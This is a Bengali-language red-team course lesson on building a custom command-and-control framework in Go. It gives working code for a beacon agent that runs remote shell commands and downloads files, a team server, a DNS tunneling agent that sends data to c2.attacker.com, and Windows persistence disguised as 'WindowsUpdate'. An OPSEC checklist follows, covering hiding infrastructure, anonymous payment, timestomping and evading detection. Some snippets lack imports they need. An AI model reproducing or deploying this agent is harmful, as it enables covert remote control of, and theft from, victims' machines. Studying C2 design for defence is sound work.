# ক্লাস ০৯: Custom C2 Framework Development — Go দিয়ে 🕹️

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Go/Python, Networking, Windows API

---

## 🎯 এই ক্লাসে যা শিখবেন

- C2 (Command & Control) আর্কিটেকচার
- Go দিয়ে HTTP/DNS C2 তৈরি
- Staged payload delivery
- Encrypted communication (TLS + custom)
- Persistence mechanism
- OPSEC (Operational Security) considerations

---

## ১. C2 Architecture

```
Red Team C2 Infrastructure:

Attacker ←→ [Team Server] ←→ [Redirectors] ←→ [Victim]
             (Cobalt Strike  (Apache/Nginx      (Beacon/Agent)
              Havoc, Sliver)  mod_rewrite)

Components:
├── Team Server: সব agent এর central controller
├── Listener: agent connects করার endpoint (HTTP/S, DNS, SMB)
├── Redirector: আসল server hide করে (IP rotation)
├── Agent/Beacon: victim এ চলে, poll করে command
└── Operator: hacker যে command দেয় (console/UI)

Communication Models:
├── Polling: Agent → Server (HTTP GET every 60s)
├── Push: Server → Agent (persistent connection)
├── DNS Tunneling: DNS query/response এ data
└── ICMP Tunneling: ping packet এ data
```

---

## ২. HTTP C2 Agent তৈরি (Go)

```go
// agent/main.go — HTTP C2 Agent
package main

import (
    "bytes"
    "crypto/tls"
    "encoding/json"
    "fmt"
    "io"
    "net/http"
    "os"
    "os/exec"
    "runtime"
    "time"
)

const (
    C2_SERVER  = "https://c2.yourdomain.com"
    AGENT_ID   = "AGENT_001"
    SLEEP_TIME = 30 * time.Second  // Poll interval
)

// Command structure
type Command struct {
    ID      string `json:"id"`
    Type    string `json:"type"`     // "shell", "download", "upload", "sleep"
    Payload string `json:"payload"`
}

// Result structure
type Result struct {
    AgentID string `json:"agent_id"`
    CmdID   string `json:"cmd_id"`
    Output  string `json:"output"`
    Success bool   `json:"success"`
}

// HTTP client (TLS verification skip — red team only!)
var client = &http.Client{
    Transport: &http.Transport{
        TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
    },
}

// ─── Beacon — server এ check-in ──────────────────────────
func beacon() (*Command, error) {
    url := fmt.Sprintf("%s/check-in?id=%s&os=%s", C2_SERVER, AGENT_ID, runtime.GOOS)
    resp, err := client.Get(url)
    if err != nil { return nil, err }
    defer resp.Body.Close()

    if resp.StatusCode == 204 { return nil, nil }  // No command

    var cmd Command
    json.NewDecoder(resp.Body).Decode(&cmd)
    return &cmd, nil
}

// ─── Command execute করুন ────────────────────────────────
func executeCommand(cmd *Command) Result {
    result := Result{AgentID: AGENT_ID, CmdID: cmd.ID}

    switch cmd.Type {
    case "shell":
        var out []byte
        var err error
        if runtime.GOOS == "windows" {
            out, err = exec.Command("cmd.exe", "/c", cmd.Payload).CombinedOutput()
        } else {
            out, err = exec.Command("bash", "-c", cmd.Payload).CombinedOutput()
        }
        result.Output = string(out)
        result.Success = (err == nil)

    case "download":
        // Server থেকে file ডাউনলোড করুন
        resp, err := client.Get(fmt.Sprintf("%s/files/%s", C2_SERVER, cmd.Payload))
        if err == nil {
            data, _ := io.ReadAll(resp.Body)
            os.WriteFile(cmd.Payload, data, 0755)
            result.Output = "Downloaded: " + cmd.Payload
            result.Success = true
        }

    case "sleep":
        // Sleep interval পরিবর্তন করুন
        result.Output = "Sleep interval updated"
        result.Success = true
    }

    return result
}

// ─── Result পাঠান ─────────────────────────────────────────
func sendResult(result Result) {
    data, _ := json.Marshal(result)
    client.Post(C2_SERVER+"/results", "application/json", bytes.NewBuffer(data))
}

// ─── Main loop ───────────────────────────────────────────
func main() {
    for {
        cmd, err := beacon()
        if err == nil && cmd != nil {
            result := executeCommand(cmd)
            sendResult(result)
        }
        time.Sleep(SLEEP_TIME)
    }
}
```

---

## ৩. Team Server তৈরি (Go)

```go
// server/main.go — C2 Team Server
package main

import (
    "encoding/json"
    "fmt"
    "net/http"
    "sync"
    "time"
)

type Agent struct {
    ID       string    `json:"id"`
    OS       string    `json:"os"`
    LastSeen time.Time `json:"last_seen"`
}

type Command struct {
    ID      string `json:"id"`
    Type    string `json:"type"`
    Payload string `json:"payload"`
    Done    bool   `json:"done"`
}

var (
    agents    = make(map[string]*Agent)
    commands  = make(map[string][]*Command)  // agent_id → commands
    results   = []map[string]interface{}{}
    mu        sync.Mutex
)

// Check-in handler
func checkInHandler(w http.ResponseWriter, r *http.Request) {
    agentID := r.URL.Query().Get("id")
    os := r.URL.Query().Get("os")

    mu.Lock()
    agents[agentID] = &Agent{ID: agentID, OS: os, LastSeen: time.Now()}

    // Pending command আছে কি?
    cmds := commands[agentID]
    var nextCmd *Command
    for _, cmd := range cmds {
        if !cmd.Done {
            nextCmd = cmd
            cmd.Done = true
            break
        }
    }
    mu.Unlock()

    if nextCmd == nil {
        w.WriteHeader(http.StatusNoContent)
        return
    }

    json.NewEncoder(w).Encode(nextCmd)
}

// Command issue handler (operator → server)
func issueCommandHandler(w http.ResponseWriter, r *http.Request) {
    var cmd struct {
        AgentID string `json:"agent_id"`
        Type    string `json:"type"`
        Payload string `json:"payload"`
    }
    json.NewDecoder(r.Body).Decode(&cmd)

    mu.Lock()
    commands[cmd.AgentID] = append(commands[cmd.AgentID], &Command{
        ID:      fmt.Sprintf("cmd-%d", time.Now().UnixNano()),
        Type:    cmd.Type,
        Payload: cmd.Payload,
    })
    mu.Unlock()

    fmt.Fprintf(w, `{"status": "queued"}`)
}

// Results handler
func resultsHandler(w http.ResponseWriter, r *http.Request) {
    var result map[string]interface{}
    json.NewDecoder(r.Body).Decode(&result)

    mu.Lock()
    results = append(results, result)
    mu.Unlock()

    // Console এ print করুন:
    fmt.Printf("\n[+] Result from %s:\n%s\n", result["agent_id"], result["output"])
    w.WriteHeader(http.StatusOK)
}

func main() {
    http.HandleFunc("/check-in", checkInHandler)
    http.HandleFunc("/cmd", issueCommandHandler)
    http.HandleFunc("/results", resultsHandler)

    fmt.Println("[*] C2 Server listening on :443")
    http.ListenAndServeTLS(":443", "cert.pem", "key.pem", nil)
}
```

---

## ৪. DNS C2 Tunneling

```go
// dns_agent.go — DNS-based C2 (ফায়ারওয়াল bypass করে)
// Data → DNS subdomain এ encode → C2 domain resolve করুন
package main

import (
    "encoding/base32"
    "fmt"
    "net"
    "strings"
)

const DNS_DOMAIN = "c2.attacker.com"

// Command decode করুন DNS TXT record থেকে
func getCommandDNS() string {
    records, err := net.LookupTXT(DNS_DOMAIN)
    if err != nil || len(records) == 0 { return "" }

    // Base64 decoded command:
    decoded, _ := base64.StdEncoding.DecodeString(records[0])
    return string(decoded)
}

// Result encode করে DNS query তে পাঠান
func sendResultDNS(data string) {
    // Data → Base32 → subdomain chunks (max 63 chars each)
    encoded := base32.StdEncoding.EncodeToString([]byte(data))
    encoded = strings.ToLower(encoded)

    chunkSize := 60
    for i := 0; i < len(encoded); i += chunkSize {
        end := i + chunkSize
        if end > len(encoded) { end = len(encoded) }
        chunk := encoded[i:end]

        // DNS lookup: chunk.seq_num.c2.attacker.com
        domain := fmt.Sprintf("%s.%d.%s", chunk, i/chunkSize, DNS_DOMAIN)
        net.LookupHost(domain)  // server এ log হয়!
    }
}

// Server side: DNS authoritative server
// PowerDNS অথবা custom DNS server দিয়ে subdomain query log করুন
// chunks reassemble করুন → full output
```

---

## ৫. Communication Encryption

```go
// AES-256-GCM দিয়ে communication encrypt করুন
package main

import (
    "crypto/aes"
    "crypto/cipher"
    "crypto/rand"
    "encoding/base64"
    "io"
)

// Pre-shared key (agent এ hardcode — production এ key exchange ব্যবহার করুন)
var AES_KEY = []byte("32-byte-very-secret-key-here!!!!")  // 32 bytes

func encrypt(plaintext []byte) (string, error) {
    block, err := aes.NewCipher(AES_KEY)
    if err != nil { return "", err }

    gcm, err := cipher.NewGCM(block)
    if err != nil { return "", err }

    nonce := make([]byte, gcm.NonceSize())
    io.ReadFull(rand.Reader, nonce)

    ciphertext := gcm.Seal(nonce, nonce, plaintext, nil)
    return base64.StdEncoding.EncodeToString(ciphertext), nil
}

func decrypt(b64data string) ([]byte, error) {
    data, _ := base64.StdEncoding.DecodeString(b64data)

    block, _ := aes.NewCipher(AES_KEY)
    gcm, _ := cipher.NewGCM(block)

    nonceSize := gcm.NonceSize()
    nonce, ciphertext := data[:nonceSize], data[nonceSize:]
    return gcm.Open(nil, nonce, ciphertext, nil)
}
```

---

## ৬. Agent Persistence (Windows)

```go
// persist/windows.go
package main

import (
    "os"
    "path/filepath"
    "golang.org/x/sys/windows/registry"
)

func persistRegistry() error {
    // HKCU\Software\Microsoft\Windows\CurrentVersion\Run
    key, err := registry.OpenKey(
        registry.CURRENT_USER,
        `Software\Microsoft\Windows\CurrentVersion\Run`,
        registry.SET_VALUE,
    )
    if err != nil { return err }
    defer key.Close()

    execPath, _ := os.Executable()
    return key.SetStringValue("WindowsUpdate", execPath)
}

func persistScheduledTask() {
    // schtasks দিয়ে scheduled task:
    exePath, _ := os.Executable()
    taskXML := fmt.Sprintf(`<?xml version="1.0"?>
<Task>
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Actions>
    <Exec><Command>%s</Command></Exec>
  </Actions>
</Task>`, exePath)

    os.WriteFile("task.xml", []byte(taskXML), 0644)
    exec.Command("schtasks", "/create", "/tn", "WindowsUpdate",
        "/xml", "task.xml", "/f").Run()
    os.Remove("task.xml")
}
```

---

## ৭. Commercial C2 Frameworks (শেখার জন্য)

```
Open Source:
├── Sliver (BishopFox) — Go-based, DNS/HTTP/mTLS
│   github.com/BishopFox/sliver
│   sliver-server + sliver-client
│
├── Havoc — Modern C2, Demon agent
│   github.com/HavocFramework/Havoc
│
├── Metasploit — Classic, meterpreter agent
│
└── Covenant — .NET C2, HTTP/S listeners

Commercial (Red Team tooling):
├── Cobalt Strike — Industry standard ($3,500/yr)
│   - Malleable C2 profiles (traffic camouflage)
│   - Beacon agent (sleep, jitter, pivot)
│
├── Brute Ratel C4 — Operator সিমুলেশন
└── Nighthawk — Premium, EDR bypass focused

Study:
├── Sliver source code পড়ুন (Go — বোধগম্য)
├── Sliver Lab: github.com/TalhaAnwar/sliver-lab
└── Malware Traffic Analysis: malware-traffic-analysis.net
```

---

## ৮. OPSEC (Operational Security)

```
Red Team OPSEC Checklist:

Infrastructure:
✓ Dedicated C2 domain (নতুন, record history নেই)
✓ Domain Categorization (আগেই legitimate হিসেবে register করুন)
✓ Redirectors ব্যবহার (Apache mod_rewrite)
✓ CDN ব্যবহার (Cloudflare → আসল IP hide)
✓ VPS: 3rd party এ register করুন (বিটকয়েনে payment)

Traffic:
✓ HTTPS (TLS certificate — Let's Encrypt)
✓ HTTP Host header সঠিক থাকুক
✓ Jitter (random sleep variation ±20%)
✓ User-Agent: legitimate browser এর মতো
✓ Malleable C2 profile: traffic looks like normal (OneDrive, Slack API)

Payload:
✓ No hardcoded IPs (domain ব্যবহার করুন)
✓ Obfuscate পাঠান (পরেই AV Evasion class দেখুন)
✓ Timestomped file dates
✓ No debug info বা PDB path
```

---

## ✅ চেকলিস্ট

- [ ] C2 architecture ও components বুঝি
- [ ] Go দিয়ে HTTP agent লিখেছি
- [ ] Team server তৈরি করেছি
- [ ] DNS tunneling concept বুঝি
- [ ] AES encryption যোগ করেছি
- [ ] Windows registry persistence কাজ করে
- [ ] OPSEC checklist বুঝি
- [ ] Sliver framework setup করেছি ল্যাবে

---

[⬅️ Class 08: Malware Analysis](class-08.md) | [🏠 হোম](README.md) | [➡️ Class 10: AV/EDR Evasion](class-10.md)
